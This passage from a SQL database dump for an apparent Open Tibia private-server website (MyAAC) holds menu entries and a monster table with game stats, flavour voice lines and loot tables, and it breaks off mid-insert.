(2900, 'atomio', 'Last Kills', 'lastkills', 0, '', 3, 4, 1),
(2901, 'atomio', 'Houses', 'houses', 0, '', 3, 5, 1),
(2902, 'atomio', 'Guilds', 'guilds', 0, '', 3, 6, 1),
(2903, 'atomio', 'Guilds Wars', 'wars', 0, 'c7770d', 3, 7, 1),
(2904, 'atomio', 'Bans', 'bans', 0, 'c7770d', 3, 8, 1),
(2905, 'atomio', 'Team', 'team', 0, 'c7770d', 3, 9, 1),
(2906, 'atomio', 'Creatures', 'creatures', 0, '', 5, 0, 1),
(2907, 'atomio', 'Spells', 'spells', 0, '', 5, 1, 1),
(2908, 'atomio', 'Commands', 'commands', 0, '', 5, 2, 1),
(2909, 'atomio', 'Server Info', 'serverInfo', 0, '', 5, 3, 1),
(2910, 'atomio', 'Experience Stages', 'experienceStages', 0, '', 5, 4, 1),
(2911, 'atomio', 'Rules', 'rules', 0, 'c7770d', 5, 5, 1),
(2912, 'atomio', 'Wiki', 'wiki', 0, '15c815', 5, 6, 1),
(2913, 'atomio', 'Download Client', 'https://drive.google.com/uc?export=download&id=1cudrhpnAasGXr0MylKfNq5rjcGVuXYA-', 0, 'c7770d', 9, 0, 1),
(2914, 'atomio', 'Buy Points', 'payment', 0, 'c7770d', 6, 0, 1),
(2915, 'atomio', 'Sell Character', 'sell_character', 0, 'c7770d', 6, 1, 1),
(2916, 'atomio', 'Buy Characters', 'characters_market', 0, 'c7770d', 6, 2, 1);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_monsters`
--

CREATE TABLE `myaac_monsters` (
  `id` int(11) NOT NULL,
  `hidden` tinyint(1) NOT NULL DEFAULT 0,
  `name` varchar(255) NOT NULL,
  `mana` int(11) NOT NULL DEFAULT 0,
  `exp` int(11) NOT NULL,
  `health` int(11) NOT NULL,
  `speed_lvl` int(11) NOT NULL DEFAULT 1,
  `use_haste` tinyint(1) NOT NULL,
  `voices` text NOT NULL,
  `immunities` varchar(255) NOT NULL,
  `elements` text DEFAULT NULL,
  `summonable` tinyint(1) NOT NULL,
  `convinceable` tinyint(1) NOT NULL,
  `pushable` tinyint(1) NOT NULL DEFAULT 0,
  `canpushitems` tinyint(1) NOT NULL DEFAULT 0,
  `canwalkonenergy` tinyint(1) NOT NULL DEFAULT 0,
  `canwalkonpoison` tinyint(1) NOT NULL DEFAULT 0,
  `canwalkonfire` tinyint(1) NOT NULL DEFAULT 0,
  `runonhealth` tinyint(1) NOT NULL DEFAULT 0,
  `hostile` tinyint(1) NOT NULL DEFAULT 0,
  `attackable` tinyint(1) NOT NULL DEFAULT 0,
  `rewardboss` tinyint(1) NOT NULL DEFAULT 0,
  `defense` int(11) NOT NULL DEFAULT 0,
  `armor` int(11) NOT NULL DEFAULT 0,
  `canpushcreatures` tinyint(1) NOT NULL DEFAULT 0,
  `race` varchar(255) NOT NULL,
  `loot` text NOT NULL,
  `summons` text DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_monsters`
--

INSERT INTO `myaac_monsters` (`id`, `hidden`, `name`, `mana`, `exp`, `health`, `speed_lvl`, `use_haste`, `voices`, `immunities`, `elements`, `summonable`, `convinceable`, `pushable`, `canpushitems`, `canwalkonenergy`, `canwalkonpoison`, `canwalkonfire`, `runonhealth`, `hostile`, `attackable`, `rewardboss`, `defense`, `armor`, `canpushcreatures`, `race`, `loot`, `summons`) VALUES
(12813, 0, 'Crusader', 0, 0, 77500, 265, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12814, 0, 'Sharpshooter', 0, 0, 50000, 265, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12815, 0, 'Wizard', 0, 0, 18804, 390, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12816, 0, 'Priest', 0, 0, 18804, 390, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12817, 0, 'Test Orc', 0, 0, 1000, 80, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2152\",\"count\":\"100\",\"chance\":\"30000\"}]', NULL),
(12818, 0, 'Grinch Clan Goblin', 0, 15000, 100, 290, 1, '[\"T\'was not me hand in your pocket!\",\"Look! Cool stuff in house. Let\'s get it!\",\"Uhh! Nobody home!\",\"Me just borrowed it!\",\"Me no steal! Me found it!\",\"Me had it for five minutes. It\'s family heirloom now!\",\"Nice human won\'t hurt little, good goblin?\",\"Gimmegimme!\",\"Invite me in you lovely house plx!\",\"Other Goblin stole it!\",\"All presents mine!\",\"Me got ugly ones purse\",\"Free itans plz!\",\"Not me! Not me!\",\"Guys, help me here! Guys? Guys???\",\"That only much dust in me pocket! Honest!\",\"Can me have your stuff?\",\"Halp, Big dumb one is after me!\",\"Uh, So many shiny things!\",\"Utani hur hur hur!\",\"Mee? Stealing? Never!!!\",\"Oh what fun it is to steal a one-horse open sleigh!\",\"Must have it! Must have it!\",\"Where me put me lockpick?\",\"Catch me if you can!\"]', '[\"physical\",\"energy\",\"fire\",\"poison\",\"ice\",\"holy\",\"death\",\"drown\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12819, 0, 'penguin summoner', 0, 200000000, 7500000, 1, 0, '[\"Credits to Multiplat.\",\"The Penguin Runner Shall Be Summoned!\",\"I will cast my magic, I will summon the Penguin Runner!\",\"The Penguin Runner will be here soon!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12820, 0, 'penguin runner', 0, 200000000, 30000000, 265, 0, '[\"Catch me!\",\"Run faaaaster!\",\"Multiplat is my bro!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12821, 0, 'Safroot', 0, 2000000, 3500000, 290, 0, '[\"Catch me!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12822, 0, 'Ugly', 0, 4000000, 30000000, 140, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12823, 0, 'DeathWing', 0, 5000000, 80000000, 140, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12824, 0, 'Zushuka', 0, 6000000, 150000000, 90, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12825, 0, 'Demontor', 0, 7000000, 300000000, 1, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(12826, 0, 'Jungle Core', 0, 430000000, 550000000, 340, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12827, 0, 'The Guru', 0, 430000000, 550000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12828, 0, 'Xiarax', 0, 430000000, 550000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12829, 0, 'Zorah', 0, 430000000, 550000000, 340, 0, '[\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"DESTRUCTION!\",\"CHAOS!\",\"DEATH TO ALL!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12830, 0, 'Frostbite Leviathan', 0, 900000000, 900000000, 290, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(12831, 0, 'Gaze of The Abyss', 0, 900000000, 900000000, 290, 1, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12832, 0, 'Skalon', 0, 900000000, 900000000, 290, 1, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12833, 0, 'Hunter of Zviath', 0, 900000000, 900000000, 290, 1, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12834, 0, 'Ancient Scarab', 0, 85000, 140000, 80, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"55\",\"chance\":\"42500\"},{\"id\":\"2666\",\"count\":\"3\",\"chance\":\"17500\"},{\"id\":\"13293\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"15000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"20000\"}]', NULL),
(12835, 0, 'High Voltage Elemental', 330, 30000, 15000, 140, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"55\",\"chance\":\"42500\"},{\"id\":\"2148\",\"count\":\"45\",\"chance\":\"42500\"},{\"id\":\"2666\",\"count\":\"3\",\"chance\":\"17500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"200\"}]', NULL),
(12836, 0, 'Cave Devourer', 0, 30000, 15000, 140, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"55\",\"chance\":\"42500\"},{\"id\":\"2148\",\"count\":\"45\",\"chance\":\"42500\"},{\"id\":\"2666\",\"count\":\"3\",\"chance\":\"17500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"200\"}]', NULL),
(12837, 0, 'Tunnel Tyrant', 0, 30000, 15000, 140, 0, '[\"I\'m the one who puts the cute into execute!\",\"I\'m here to punish!\",\"Justice is swift and unavoidable!\",\"I\'ll bring justice!\",\"There is excellence in execution!\",\"Your sentence is death!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"55\",\"chance\":\"42500\"},{\"id\":\"2148\",\"count\":\"45\",\"chance\":\"42500\"},{\"id\":\"2666\",\"count\":\"3\",\"chance\":\"17500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"200\"}]', NULL),
(12838, 0, 'Big Foot', 0, 460, 950, 290, 1, '[\"Yooodelaaahooohooo!\",\"Yooodelaaaheeeheee!\"]', '[\"physical\",\"energy\",\"fire\",\"poison\",\"ice\",\"holy\",\"death\",\"drown\",\"lifedrain\",\"paralyze\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12839, 0, 'Bomberman', 0, 0, 50000, 1, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12840, 0, 'Betrayed Wraith', 0, 503841, 500000, 190, 1, '[\"Rrrah!\",\"Gnarr!\",\"Tcharrr!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12841, 0, 'Blightwalker', 0, 503841, 500000, 190, 0, '[\"I can see you decaying!\",\"Let me taste your mortality!\",\"Your lifeforce is waning!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12842, 0, 'Choking Fear', 0, 450500, 420000, 190, 0, '[\"Ah, sweet air... don\'t you miss it?\",\"Murr tat muuza!\",\"kchh\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12843, 0, 'Dark Torturer', 0, 503841, 500000, 190, 0, '[\"You like it, don\'t you?\",\"IahaEhheAie!\",\"It\'s party time!\",\"Harrr, Harrr!\",\"The torturer is in!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12844, 0, 'Demon Outcast', 0, 503841, 500000, 190, 0, '[\"Back in the evil business!\",\"This prison break will have casualties!\",\"At last someone to hurt\",\"No one will imprison me again!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12845, 0, 'Energy Elemental', 0, 550, 500, 1, 0, '[]', '[\"fire\",\"energy\",\"ice\",\"lifedrain\",\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2124\",\"count\":1,\"chance\":\"2090\"},{\"id\":2148,\"count\":\"100\",\"chance\":\"50000\"},{\"id\":2148,\"count\":\"70\",\"chance\":\"48070\"},{\"id\":2150,\"count\":\"2\",\"chance\":\"5030\"},{\"id\":2204,\"count\":1,\"chance\":\"920\"},{\"id\":2170,\"count\":1,\"chance\":\"1050\"},{\"id\":2189,\"count\":1,\"chance\":\"610\"},{\"id\":2399,\"count\":\"5\",\"chance\":\"9940\"},{\"id\":2425,\"count\":1,\"chance\":\"3630\"},{\"id\":2515,\"count\":1,\"chance\":\"270\"},{\"id\":7449,\"count\":1,\"chance\":\"5980\"},{\"id\":7589,\"count\":1,\"chance\":\"7870\"},{\"id\":7620,\"count\":1,\"chance\":\"11790\"},{\"id\":\"7838\",\"count\":\"10\",\"chance\":\"10050\"}]', NULL),
(12846, 0, 'Frazzlemaw', 0, 250000, 315000, 190, 0, '[\"Mwaaaahnducate youuuuuu *gurgle*\",\"mwaaah!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12847, 0, 'Guzzlemaw', 0, 320000, 350000, 190, 0, '[\"Gmmmooooh! *chomp*\",\"MWAAAH! *gurgle*\",\"*chomp* Mmmoh! *chomp*\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"20\"},{\"id\":\"45692\",\"count\":\"1\",\"chance\":\"20\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12848, 0, 'Hellhound', 0, 503841, 500000, 190, 1, '[\"GROOOWL!\",\"GRRRRR!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12849, 0, 'Juggernaut', 0, 503841, 500000, 190, 1, '[\"RAAARRR!\",\"GRRRRRR!\",\"WAHHHH!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"},{\"id\":\"33310\",\"count\":\"1\",\"chance\":\"50\"}]', NULL),
(12850, 0, 'Retching Horror', 0, 450000, 420000, 190, 0, '[\"Wait for us, little maggot...\",\"We will devour you...\",\"My little beetles, go forth, eat, feast!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12851, 0, 'Shock Head', 0, 2300, 4200, 1, 0, '[\"<brrzz>\",\"Thun... Thun... THUNDER!\"]', '[\"earth\",\"fire\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":2146,\"count\":1,\"chance\":\"5030\"},{\"id\":2148,\"count\":\"100\",\"chance\":\"41980\"},{\"id\":2148,\"count\":\"94\",\"chance\":\"50000\"},{\"id\":2498,\"count\":1,\"chance\":\"170\"}]', NULL),
(12852, 0, 'Silencer', 0, 250000, 315000, 190, 1, '[\"Prrrroooaaaah!!! PRROAAAH!!\",\"PRRRROOOOOAAAAAHHHH!!!\",\"HUUUSSSSSSSSH!!\",\"Hussssssh!!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12853, 0, 'Terrorsleep', 0, 5900, 7200, 1, 1, '[\"Aktat Roshok! Marruk!\",\"I will eat you in your sleep.\",\"I am the darkness around you...\"]', '[\"earth\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":2147,\"count\":\"3\",\"chance\":\"13220\"},{\"id\":2148,\"count\":\"197\",\"chance\":\"99950\"},{\"id\":2149,\"count\":1,\"chance\":\"13080\"},{\"id\":2150,\"count\":\"3\",\"chance\":\"14630\"},{\"id\":2152,\"count\":\"9\",\"chance\":\"99950\"},{\"id\":\"giant sword\",\"count\":1,\"chance\":\"1690\"},{\"id\":5895,\"count\":1,\"chance\":\"2280\"},{\"id\":2475,\"count\":1,\"chance\":\"1640\"},{\"id\":2476,\"count\":1,\"chance\":\"2140\"},{\"id\":5909,\"count\":1,\"chance\":\"3920\"},{\"id\":5912,\"count\":1,\"chance\":\"3420\"},{\"id\":2656,\"count\":1,\"chance\":\"1280\"},{\"id\":22396,\"count\":1,\"chance\":\"870\"},{\"id\":5911,\"count\":1,\"chance\":\"1090\"},{\"id\":7590,\"count\":\"2\",\"chance\":\"34910\"},{\"id\":8473,\"count\":1,\"chance\":\"21970\"},{\"id\":\"small topaz\",\"count\":\"2\",\"chance\":\"14720\"},{\"id\":18413,\"count\":1,\"chance\":\"8660\"},{\"id\":18418,\"count\":1,\"chance\":\"11850\"},{\"id\":18419,\"count\":1,\"chance\":\"16550\"},{\"id\":\"22363\",\"count\":1,\"chance\":\"2230\"},{\"id\":22537,\"count\":1,\"chance\":\"13000\"},{\"id\":22538,\"count\":1,\"chance\":\"16680\"}]', NULL),
(12854, 0, 'Enfeebled Silencer', 0, 1100, 1100, 1, 1, '[\"Prrrroooaaaah!!! PRROAAAH!!\",\"PRRRROOOOOAAAAAHHHH!!!\",\"HUUUSSSSSSSSH!!\",\"Hussssssh!!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2152\",\"count\":\"8\",\"chance\":\"40500\"},{\"id\":\"2165\",\"count\":1,\"chance\":\"1260\"},{\"id\":\"2195\",\"count\":1,\"chance\":\"480\"},{\"id\":\"7368\",\"count\":\"10\",\"chance\":\"7010\"},{\"id\":\"7387\",\"count\":1,\"chance\":\"720\"},{\"id\":\"7407\",\"count\":1,\"chance\":\"1500\"},{\"id\":\"7451\",\"count\":1,\"chance\":\"920\"},{\"id\":\"7454\",\"count\":1,\"chance\":\"890\"},{\"id\":\"7885\",\"count\":1,\"chance\":\"820\"},{\"id\":\"7886\",\"count\":1,\"chance\":\"900\"},{\"id\":\"22534\",\"count\":1,\"chance\":\"3640\"},{\"id\":28999,\"count\":1,\"chance\":\"11680\"}]', NULL),
(12855, 0, 'Weakened Frazzlemaw', 450, 1000, 1200, 1, 0, '[\"Mwaaaahnducate youuuuuu *gurgle*\",\"mwaaah!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12856, 0, 'Sight of Surrender', 0, 800000, 780000, 190, 1, '[\"BOW LOW!\",\"FEEL THE TRUE MEANING OF VANQUISH!\",\"HAHAHAHA DO YOU WANT TO AMUSE YOUR MASTER?\",\"NOW YOU WILL SURRENDER!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
